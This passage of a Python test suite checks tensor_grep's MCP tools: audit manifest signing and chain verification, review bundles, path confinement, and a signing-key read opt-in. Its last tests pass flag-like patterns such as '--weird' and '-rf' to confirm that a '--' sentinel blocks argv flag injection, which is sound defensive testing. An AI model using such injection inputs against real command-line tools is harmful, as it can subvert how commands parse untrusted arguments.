    # path before it reaches the native argv (mirrors resolved_manifest's own confinement).
    assert mock_run.call_args.args[0] == [
        "tg.exe",
        "run",
        "--lang",
        "python",
        "--rewrite",
        "lambda $$$ARGS: $EXPR",
        "--apply",
        "--audit-manifest",
        str(resolved_manifest),
        "--json",
        "--",
        "def $F($$$ARGS): return $EXPR",
        str(source.resolve()),
    ]


def test_tg_rewrite_apply_records_generated_audit_manifest_in_history_index(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    project = tmp_path / "project"
    audit_dir = project / ".tensor-grep" / "audit"
    audit_dir.mkdir(parents=True)
    source = project / "sample.py"
    source.write_text('print("x")\n', encoding="utf-8")
    manifest_path = audit_dir / "rewrite-audit.json"
    manifest_payload = _write_audit_manifest(manifest_path, project_root=project)
    # round-5 security: audit_manifest is confined to cwd; the manifest already lives
    # under `project`, so anchor cwd there.
    monkeypatch.chdir(project)
    payload = {
        "version": 1,
        "schema_version": 1,
        "routing_backend": "AstBackend",
        "routing_reason": "ast-native",
        "sidecar_used": False,
        "audit_manifest": {
            "path": str(manifest_path),
            "file_count": 1,
            "applied_edit_count": 1,
            "signed": False,
            "signature_kind": None,
        },
        "plan": {"total_edits": 1},
        "verification": None,
        "validation": None,
    }

    with (
        patch("tensor_grep.cli.mcp_server.resolve_native_tg_binary", return_value=Path("tg.exe")),
        patch(
            "tensor_grep.cli.process_containment.run_contained_command",
            return_value=CompletedProcess(
                args=["tg.exe"],
                returncode=0,
                stdout=json.dumps(payload),
                stderr="",
            ),
        ),
    ):
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
            audit_manifest=str(manifest_path),
        )

    parsed = json.loads(out)
    # audit A4: tolerate the added mcp_contract_version envelope key.
    assert _project_onto(parsed, payload) == payload
    assert parsed["mcp_contract_version"] == mcp_server._TG_MCP_SERVER_CONTRACT_VERSION
    index_payload = json.loads((audit_dir / "index.json").read_text(encoding="utf-8"))
    assert index_payload["version"] == 1
    assert index_payload["manifests"] == [
        {
            "manifest_sha256": manifest_payload["manifest_sha256"],
            "kind": "rewrite-audit-manifest",
            "created_at": "2026-03-23T12:00:00Z",
            "file_path": str(manifest_path.resolve()),
            "previous_manifest_sha256": None,
        }
    ]


def test_tg_rewrite_apply_supports_optional_audit_signing_key_flag(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    # round-5 security: audit_manifest is confined to cwd, and audit_signing_key (a secret
    # READ) requires the explicit opt-in env var. Anchor cwd + opt in to exercise the
    # legitimate flag-forwarding path.
    cwd = tmp_path / "repo"
    cwd.mkdir()
    source = cwd / "src.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")
    monkeypatch.chdir(cwd)
    monkeypatch.setenv("TG_MCP_ALLOW_AUDIT_SIGNING_KEY_READ", "1")
    resolved_manifest = cwd / "rewrite-audit.json"

    payload = {
        "version": 1,
        "schema_version": 1,
        "routing_backend": "AstBackend",
        "routing_reason": "ast-native",
        "sidecar_used": False,
        "audit_manifest": {
            "path": str(resolved_manifest),
            "file_count": 1,
            "applied_edit_count": 1,
            "signed": True,
            "signature_kind": "hmac-sha256",
        },
        "plan": {"total_edits": 1},
        "verification": None,
        "validation": None,
    }

    with (
        patch("tensor_grep.cli.mcp_server.resolve_native_tg_binary", return_value=Path("tg.exe")),
        patch(
            "tensor_grep.cli.process_containment.run_contained_command",
            return_value=CompletedProcess(
                args=["tg.exe"],
                returncode=0,
                stdout=json.dumps(payload),
                stderr="",
            ),
        ) as mock_run,
    ):
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
            audit_manifest="rewrite-audit.json",
            audit_signing_key="C:/repo/audit.key",
        )

    parsed = json.loads(out)
    # audit A4: tolerate the added mcp_contract_version envelope key.
    assert _project_onto(parsed, payload) == payload
    assert parsed["mcp_contract_version"] == mcp_server._TG_MCP_SERVER_CONTRACT_VERSION
    # round-8 (audit #95): path="src" is now confined+resolved to an absolute cwd-relative
    # path before it reaches the native argv (mirrors resolved_manifest's own confinement).
    assert mock_run.call_args.args[0] == [
        "tg.exe",
        "run",
        "--lang",
        "python",
        "--rewrite",
        "lambda $$$ARGS: $EXPR",
        "--apply",
        "--audit-manifest",
        str(resolved_manifest),
        "--audit-signing-key",
        "C:/repo/audit.key",
        "--json",
        "--",
        "def $F($$$ARGS): return $EXPR",
        str((cwd / "src.py").resolve()),
    ]


def test_tg_audit_manifest_verify_supports_signed_manifests(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)  # cwd = the read-path confinement anchor (audit #7)
    # signing_key read is gated behind an explicit opt-in (audit #81 #12).
    monkeypatch.setenv("TG_MCP_ALLOW_AUDIT_SIGNING_KEY_READ", "1")
    manifest_path = tmp_path / "rewrite-audit.json"
    signing_key_path = tmp_path / "audit.key"
    signing_key = b"top-secret"
    signing_key_path.write_bytes(signing_key)
    payload = _write_audit_manifest(manifest_path, signing_key=signing_key)

    out = mcp_server.tg_audit_manifest_verify(
        str(manifest_path),
        signing_key=str(signing_key_path),
    )

    parsed = json.loads(out)
    assert parsed["routing_reason"] == "audit-manifest-verify"
    assert parsed["manifest_sha256"] == payload["manifest_sha256"]
    assert parsed["checks"] == {
        "digest_valid": True,
        "chain_valid": True,
        "signature_valid": True,
    }
    assert parsed["valid"] is True
    assert parsed["errors"] == []


def test_tg_audit_history_refuses_unretained_directory(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_audit_tools, mcp_server

    monkeypatch.setattr(
        mcp_audit_tools,
        "_confine_mcp_path",
        lambda *_args, **_kwargs: pytest.fail("history must refuse before path traversal"),
    )
    payload = json.loads(mcp_server.tg_audit_history(str(tmp_path)))
    assert payload["error"]["code"] == "unsupported_option"


def test_tg_audit_history_refusal_does_not_reveal_directory_contents(tmp_path):
    from tensor_grep.cli import mcp_server

    (tmp_path / "outside-secret.json").write_text("sensitive", encoding="utf-8")
    payload = json.loads(mcp_server.tg_audit_history(str(tmp_path)))
    assert payload["error"]["code"] == "unsupported_option"
    assert "sensitive" not in json.dumps(payload)


def test_tg_audit_diff_matches_cli_json_schema(tmp_path, monkeypatch):
    from tensor_grep.cli import audit_manifest, mcp_server

    monkeypatch.chdir(tmp_path)  # cwd = the read-path confinement anchor (audit #7)
    left_path = tmp_path / "left.json"
    right_path = tmp_path / "right.json"
    _write_audit_manifest(left_path)
    right_payload = _write_audit_manifest(right_path)
    right_payload["kind"] = "rewrite-plan-manifest"
    right_payload["reviewer"] = "alice"
    right_payload["files"][0]["after_sha256"] = "c" * 64
    right_payload["manifest_sha256"] = hashlib.sha256(
        _canonical_manifest_bytes(right_payload)
    ).hexdigest()
    right_path.write_text(json.dumps(right_payload, indent=2), encoding="utf-8")

    payload = json.loads(mcp_server.tg_audit_diff(str(left_path), str(right_path)))

    _assert_audit_manifest_envelope(payload, routing_reason="audit-manifest-diff")
    assert payload["added"] == {"reviewer": "alice"}
    assert payload["removed"] == {}
    assert (
        payload["changed"] == audit_manifest.diff_audit_manifests(left_path, right_path)["changed"]
    )


def test_tg_audit_diff_reports_not_found(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)  # cwd = the read-path confinement anchor (audit #7)
    missing_left = tmp_path / "missing-left.json"
    missing_right = tmp_path / "missing-right.json"

    out = mcp_server.tg_audit_diff(str(missing_left), str(missing_right))

    parsed = json.loads(out)
    assert parsed["routing_reason"] == "audit-manifest-diff"
    assert parsed["error"]["code"] == "not_found"


def test_tg_audit_diff_reports_invalid_json(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)  # cwd = the read-path confinement anchor (audit #7)
    left_path = tmp_path / "left.json"
    right_path = tmp_path / "right.json"
    _write_audit_manifest(left_path)
    right_path.write_text("{not valid json", encoding="utf-8")

    out = mcp_server.tg_audit_diff(str(left_path), str(right_path))

    parsed = json.loads(out)
    assert parsed["routing_reason"] == "audit-manifest-diff"
    assert parsed["error"]["code"] == "invalid_json"


def test_tg_audit_manifest_verify_reports_invalid_input_for_empty_path():
    from tensor_grep.cli import mcp_server

    out = mcp_server.tg_audit_manifest_verify("")

    parsed = json.loads(out)
    assert parsed["routing_reason"] == "audit-manifest-verify"
    assert parsed["error"]["code"] == "invalid_input"


def test_tg_audit_manifest_verify_reports_chain_failure(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)  # cwd = the read-path confinement anchor (audit #7)
    previous_manifest_path = tmp_path / "previous-audit.json"
    _write_audit_manifest(previous_manifest_path)
    manifest_path = tmp_path / "rewrite-audit.json"
    wrong_previous = "f" * 64
    _write_audit_manifest(manifest_path, previous_manifest_sha256=wrong_previous)

    out = mcp_server.tg_audit_manifest_verify(
        str(manifest_path),
        previous_manifest=str(previous_manifest_path),
    )

    parsed = json.loads(out)
    assert parsed["checks"]["digest_valid"] is True
    assert parsed["checks"]["chain_valid"] is False
    assert parsed["checks"]["signature_valid"] is True
    assert parsed["valid"] is False
    assert "Previous manifest digest does not match previous_manifest_sha256." in parsed["errors"]


@requires_checkpoint_creation
def test_tg_review_bundle_create_matches_bundle_schema(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_audit_tools, mcp_server
    from tensor_grep.cli.checkpoint_store import create_checkpoint

    project = tmp_path / "project"
    audit_dir = project / ".tensor-grep" / "audit"
    audit_dir.mkdir(parents=True)
    (project / "src").mkdir(parents=True)
    (project / "src" / "sample.py").write_text("print('hello')\n", encoding="utf-8")
    monkeypatch.chdir(project)  # cwd = the read-path confinement anchor (audit #7)

    previous_path = audit_dir / "previous.json"
    previous_payload = _write_audit_manifest(previous_path, project_root=project)
    current_path = audit_dir / "current.json"
    _write_audit_manifest(
        current_path,
        previous_manifest_sha256=str(previous_payload["manifest_sha256"]),
        project_root=project,
    )
    scan_path = project / "scan.json"
    scan_payload = _write_scan_results(scan_path)
    checkpoint = create_checkpoint(str(project))

    with patch.object(
        mcp_audit_tools,
        "_read_confined_mcp_path",
        side_effect=AssertionError("checkpoint refusal must precede artifact reads"),
    ):
        refused = json.loads(
            mcp_server.tg_review_bundle_create(
                manifest_path=str(current_path),
                scan_path=str(scan_path),
                checkpoint_id=checkpoint.checkpoint_id,
                previous_manifest=str(previous_path),
            )
        )
    assert refused["error"]["code"] == "unsupported_option"

    out = mcp_server.tg_review_bundle_create(
        manifest_path=str(current_path),
        scan_path=str(scan_path),
        previous_manifest=str(previous_path),
    )

    parsed = json.loads(out)
    assert parsed["routing_reason"] == "review-bundle-create"
    assert parsed["scan_results"] == scan_payload
    assert parsed.get("checkpoint_metadata") is None
    assert parsed["diff"]["changed"]["previous_manifest_sha256"] == {
        "old": None,
        "new": previous_payload["manifest_sha256"],
    }


def test_tg_review_bundle_verify_reports_invalid_integrity(tmp_path, monkeypatch):
    from tensor_grep.cli import audit_manifest as audit_manifest_module
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)  # cwd = the read-path confinement anchor (audit #7)
    project = tmp_path / "project"
    audit_dir = project / ".tensor-grep" / "audit"
    audit_dir.mkdir(parents=True)
    (project / "src").mkdir(parents=True)
    (project / "src" / "sample.py").write_text("print('hello')\n", encoding="utf-8")
    manifest_path = audit_dir / "current.json"
    _write_audit_manifest(manifest_path, project_root=project)
    bundle_path = tmp_path / "review-bundle.json"
    audit_manifest_module.create_review_bundle(manifest_path, output_path=bundle_path)

    tampered = json.loads(bundle_path.read_text(encoding="utf-8"))
    tampered["bundle_sha256"] = "0" * 64
    bundle_path.write_text(json.dumps(tampered, indent=2), encoding="utf-8")

    out = mcp_server.tg_review_bundle_verify(str(bundle_path))

    parsed = json.loads(out)
    assert parsed["routing_reason"] == "review-bundle-verify"
    assert parsed["checks"]["audit_manifest"]["valid"] is True
    assert parsed["bundle_integrity"]["valid"] is False
    assert parsed["valid"] is False


def test_tg_rewrite_diff_wraps_unified_diff_with_routing_metadata(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    diff_preview = "--- a/file.py\n+++ b/file.py\n@@ -1,1 +1,1 @@\n-old\n+new\n"

    with (
        patch("tensor_grep.cli.mcp_server.resolve_native_tg_binary", return_value=Path("tg.exe")),
        patch(
            "tensor_grep.cli.process_containment.run_contained_command",
            return_value=CompletedProcess(
                args=["tg.exe"],
                returncode=0,
                stdout=diff_preview,
                stderr="",
            ),
        ) as mock_run,
    ):
        out = mcp_server.tg_rewrite_diff(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
        )

    parsed = json.loads(out)
    assert parsed["routing_backend"] == "AstBackend"
    assert parsed["routing_reason"] == "ast-native"
    assert parsed["sidecar_used"] is False
    expected_diff = diff_preview.replace(
        "--- a/file.py", f"--- a/{Path.cwd() / 'file.py'}"
    ).replace("+++ b/file.py", f"+++ b/{Path.cwd() / 'file.py'}")
    assert parsed["diff"] == expected_diff
    # The single-file primary path is confined before it reaches the native argv.
    assert mock_run.call_args.args[0] == [
        "tg.exe",
        "run",
        "--lang",
        "python",
        "--rewrite",
        "lambda $$$ARGS: $EXPR",
        "--diff",
        "--",
        "def $F($$$ARGS): return $EXPR",
        str(source.resolve()),
    ]


def test_mcp_rewrite_relative_paths_are_restored_to_public_paths(tmp_path: Path) -> None:
    from tensor_grep.cli import mcp_rewrite_tools

    authorization = {
        "path": str(tmp_path / "src"),
        "scope": str(tmp_path / "src"),
        "is_directory": True,
    }
    payload = json.loads(
        mcp_rewrite_tools._restore_primary_rewrite_paths(
            '{"edits":[{"file":"./sample.py"}]}', authorization
        )
    )
    assert payload["edits"][0]["file"] == str(tmp_path / "src" / "sample.py")
    diff = mcp_rewrite_tools._restore_primary_diff_paths(
        "--- a/./sample.py\n+++ b/./sample.py\n",
        authorization,
    )
    assert diff == (
        f"--- a/{tmp_path / 'src' / 'sample.py'}\n+++ b/{tmp_path / 'src' / 'sample.py'}\n"
    )


def test_mcp_rewrite_apply_fails_closed_without_native_path_capability(monkeypatch, tmp_path: Path):
    from tensor_grep.cli import mcp_server

    source = tmp_path / "sample.py"
    source.write_text("value = 1\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)
    monkeypatch.setattr(mcp_server, "_embedded_rewrite_available", lambda: True)
    monkeypatch.setattr(
        mcp_server,
        "_execute_embedded_rewrite_json",
        lambda **_kwargs: pytest.fail("MCP rewrite used an unpinned embedded path"),
    )

    payload = json.loads(
        mcp_server.tg_rewrite_apply(
            pattern="value = 1",
            replacement="value = 2",
            lang="python",
            path=str(source),
        )
    )
    assert payload["error"]["code"] == "unavailable"


def test_tg_rewrite_plan_returns_structured_error_for_missing_path():
    from tensor_grep.cli import mcp_server

    # round-8 (audit #95): an absolute out-of-cwd path is now refused by CONFINEMENT before
    # ever reaching the "Path not found" existence check this test exercises -- use a
    # relative, in-root-but-nonexistent path so the existence check is still what fires.
    out = mcp_server.tg_rewrite_plan(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path="definitely-missing-for-mcp-server-tests",
    )

    parsed = json.loads(out)
    assert parsed["routing_backend"] == "AstBackend"
    assert parsed["routing_reason"] == "ast-native"
    assert parsed["error"]["code"] == "invalid_input"
    assert "Path not found" in parsed["error"]["message"]
    assert "Traceback" not in parsed["error"]["message"]


def test_tg_index_search_refuses_even_when_native_binary_exists(monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.setattr(
        mcp_server,
        "resolve_native_tg_binary",
        lambda: pytest.fail("unanchored index search reached native resolution"),
    )
    out = mcp_server.tg_index_search(pattern="ERROR", path="src")

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unsupported_option"
    assert "index root is retained" in parsed["error"]["message"]


def test_tg_index_search_returns_structured_error_for_missing_path():
    from tensor_grep.cli import mcp_server

    # round-8 (audit #95): an absolute out-of-cwd path is now refused by CONFINEMENT before
    # ever reaching the "Path not found" existence check this test exercises -- use a
    # relative, in-root-but-nonexistent path so the existence check is still what fires.
    out = mcp_server.tg_index_search(
        pattern="ERROR",
        path="definitely-missing-for-mcp-server-tests",
    )

    parsed = json.loads(out)
    assert parsed["routing_backend"] == "TrigramIndex"
    assert parsed["error"]["code"] == "unsupported_option"
    assert "Traceback" not in parsed["error"]["message"]


# --- round-3 security: native-argv flag-injection sentinel -------------------------
#
# The MCP rewrite/index-search tools build a native `tg` command that ends with the
# user-controlled pattern (and path) as trailing positionals. Without an end-of-options
# `--` sentinel, a pattern beginning with `-` is parsed by the native binary as a flag
# (`error: unexpected argument '--weird' found`) — flag/argv injection AND a latent
# correctness break. Verified against the real binary: `tg search -- --weird PATH` and
# `tg run --lang python --rewrite bar --json -- -x PATH` both parse the value literally.


def test_index_search_command_ends_options_before_user_positionals() -> None:
    from tensor_grep.cli import mcp_server

    cmd = mcp_server._build_index_search_command(
        pattern="--weird", path="/tmp/x", native_binary="/fake/tg"
    )

    assert "--" in cmd, "user positionals must follow an end-of-options sentinel"
    sentinel = cmd.index("--")
    # Everything after `--` is the untrusted pattern/path, in order, and nothing else.
    assert cmd[sentinel + 1 :] == ["--weird", "/tmp/x"]


def test_rewrite_command_ends_options_before_user_positionals() -> None:
    from tensor_grep.cli import mcp_server

    cmd = mcp_server._build_rewrite_command(
        pattern="-x",
        replacement="bar",
        lang="python",
        path="/tmp/x",
        mode="plan",
        native_binary="/fake/tg",
    )

    assert "--" in cmd, "user positionals must follow an end-of-options sentinel"
    sentinel = cmd.index("--")
    assert cmd[sentinel + 1 :] == ["-x", "/tmp/x"]


def test_rewrite_apply_command_still_sentinels_positionals() -> None:
    # The apply mode adds flags (--apply/--verify/--json); the sentinel must still sit
    # immediately before the pattern/path so those flags are unaffected but the user
    # positionals cannot be re-interpreted as flags.
    from tensor_grep.cli import mcp_server

    cmd = mcp_server._build_rewrite_command(
        pattern="-rf",
        replacement="bar",
        lang="python",
        path="/tmp/x",
        mode="apply",
        verify=True,
        native_binary="/fake/tg",
    )

    assert cmd[-3:] == ["--", "-rf", "/tmp/x"]
    assert "--apply" in cmd and "--json" in cmd
